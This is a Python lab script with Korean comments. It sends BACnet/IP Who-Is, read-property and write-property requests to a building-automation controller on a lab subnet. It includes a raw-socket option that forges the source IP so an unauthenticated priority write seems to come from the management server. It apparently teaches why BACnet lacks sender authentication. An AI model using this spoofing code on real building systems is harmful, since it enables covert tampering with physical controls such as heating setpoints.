#!/usr/bin/env python3
"""실습 12 3부: BACnet/IP 클라이언트. 관리 서버(bms)와 공격자(rogue)가 같은 도구를 쓴다.
BACnet/IP에는 보낸 쪽을 증명하는 칸이 없어서, 도구가 같으면 패킷도 같다.
  python3 bacnet_tool.py whois                      # 브로드캐스트로 장치 찾기
  python3 bacnet_tool.py read  [--prop priority-array]
  python3 bacnet_tool.py write 35 [--prio 16]       # 우선순위를 빼면 16번
  python3 bacnet_tool.py write null --prio 1        # 그 칸을 해제
  python3 bacnet_tool.py write 35 --prio 8 --spoof 10.82.0.10   # 보낸 주소를 바꿔 보낸다(응답은 못 받음)
"""
import argparse, socket, sys, random
sys.path.insert(0, "/lab/labs/ch12")
import bacnetlib as b
p = argparse.ArgumentParser(); p.add_argument("cmd", choices=["whois", "read", "write"]); p.add_argument("value", nargs="?")
p.add_argument("--to", default="10.82.0.20"); p.add_argument("--bcast", default="10.82.0.255")
p.add_argument("--prio", type=int); p.add_argument("--spoof"); p.add_argument("--prop", default="present-value")
a = p.parse_args()
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
s.bind(("0.0.0.0", b.PORT)); s.settimeout(2)
inv = random.randrange(256)
if a.cmd == "whois":
    s.sendto(b.whois(), (a.bcast, b.PORT))
    try:
        while True:
            pkt, src = s.recvfrom(1500); r = b.parse(pkt)
            if r and r.get("service") == b.SVC_IAM and r["kind"] == 1: print(f"I-Am: 장치 {r['device']} ({src[0]})")
    except socket.timeout: sys.exit(0)
if a.cmd == "read":
    pkt = b.read_req(inv, 1, a.prop)
else:
    v = None if a.value.lower() == "null" else float(a.value)
    pkt = b.write_req(inv, 1, v, a.prio)
print("보냄", pkt.hex(" "))
if a.spoof:   # UDP는 핸드셰이크가 없어서, 보낸 주소를 바꾼 패킷 하나로 명령이 전달된다
    import struct
    udp = struct.pack(">HHHH", b.PORT, b.PORT, 8 + len(pkt), 0) + pkt          # UDP 검사합 0 = 계산 안 함(IPv4에서 허용)
    ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), 0, 0, 64, 17, 0,
                     socket.inet_aton(a.spoof), socket.inet_aton(a.to))      # IP 헤더 검사합은 커널이 채운다
    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    raw.sendto(ip + udp, (a.to, 0))
    sys.exit(f"보낸 주소를 {a.spoof}(으)로 바꿔 보냄. 응답은 그 주소로 가므로 여기서는 볼 수 없다")
s.sendto(pkt, (a.to, b.PORT))
try:
    while True:
        pkt, src = s.recvfrom(1500); r = b.parse(pkt)
        if r and r.get("invoke") == inv and r["kind"] != 0: break
except socket.timeout:
    sys.exit("응답 없음")
if r["kind"] == 2: print("SimpleACK: 쓰기 수락됨")
elif r["kind"] == 5: print("Error: 쓰기 거부됨")
elif a.prop == "priority-array":
    print("우선순위 배열:", " ".join(f"{i+1}:{'-' if v is None else v}" for i, v in enumerate(r["values"])))
else: print(f"현재 값: {r['values'][0]:.1f}°C")
